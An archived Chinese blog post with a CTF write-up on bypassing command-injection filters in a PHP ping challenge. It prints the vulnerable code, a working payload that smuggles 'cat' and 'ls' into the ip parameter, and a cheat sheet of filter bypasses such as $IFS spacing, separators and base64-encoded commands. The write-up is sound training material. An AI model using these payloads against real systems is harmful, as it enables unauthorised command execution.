---
title: 关于命令执行的几种简单绕过方法
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/79
published_at: '2022-03-10'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Hugo
- FixIt
- 知识
- Writeup
summary: 例题[GXYCTF2019]Ping Ping Ping 目的是通过发送get请求绕过执行命令 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 <?php if(isset($_GET['ip'])){
  $ip = $_GET['ip']; if(preg_match("/\&...
license: 版权归原作者所有
content_hash: sha256:bf6794b4e1df207fa3e0b45297fb3987e50905686e558b67773c29ac39f32095
---

> **原文标题**：关于命令执行的几种简单绕过方法
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/79>
> **发布日期**：2022-03-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-01-29，文中内容可能已过时。

## 例题

**[GXYCTF2019]Ping Ping Ping**

目的是通过发送get请求绕过执行命令

```
<?php
if(isset($_GET['ip'])){
  $ip = $_GET['ip'];
  if(preg_match("/\&|\/|\?|\*|\<|[\x{00}-\x{1f}]|\>|\'|\"|\\|\(|\)|\[|\]|\{|\}/", $ip, $match)){
	echo preg_match("/\&|\/|\?|\*|\<|[\x{00}-\x{20}]|\>|\'|\"|\\|\(|\)|\[|\]|\{|\}/", $ip, $match);
	die("fxck your symbol!");
  } else if(preg_match("/ /", $ip)){
	die("fxck your space!");
  } else if(preg_match("/bash/", $ip)){
	die("fxck your bash!");
  } else if(preg_match("/.*f.*l.*a.*g.*/", $ip)){
	die("fxck your flag!");
  }
  $a = shell_exec("ping -c 4 ".$ip);
  echo "<pre>";
  print_r($a);
}
?>
```

这是过滤脚本

用$IFS$9代替空格

我直接用的[![catls](http://blog.shenghuo2.top/usr/uploads/2022/03/2964841111.png)](http://blog.shenghuo2.top/usr/uploads/2022/03/2964841111.png?size=large)

循环套用打印出ls展示的文件

payload:

```
xxxxx.node4.buuoj.cn:81/?ip=8.8.8.8;cat$IFS$9`ls`
```

### 命令执行的空格代替

$IFS

${IFS}

$IFS$9 $9指传过来的第9个参数

%09用于url传递

### 命令执行的分隔符

换行符 %0a

回车符 %0d

管道符 |

连续指令 ;

后台进程 &

逻辑 || &&

### 命令执行的绕过

**变量替换**

a=l;b=s;$a$b

会以"ls"命令执行

**base64编码**

```
`echo Y2F0IGBsc2A= | base64 -d`
```

> Y2F0IGBsc2A=解码后是[![catls](http://blog.shenghuo2.top/usr/uploads/2022/03/2964841111.png)](http://blog.shenghuo2.top/usr/uploads/2022/03/2964841111.png?size=large)
>
> base64 -d 解密
>
> `` 对解密这个结果再去执行命令
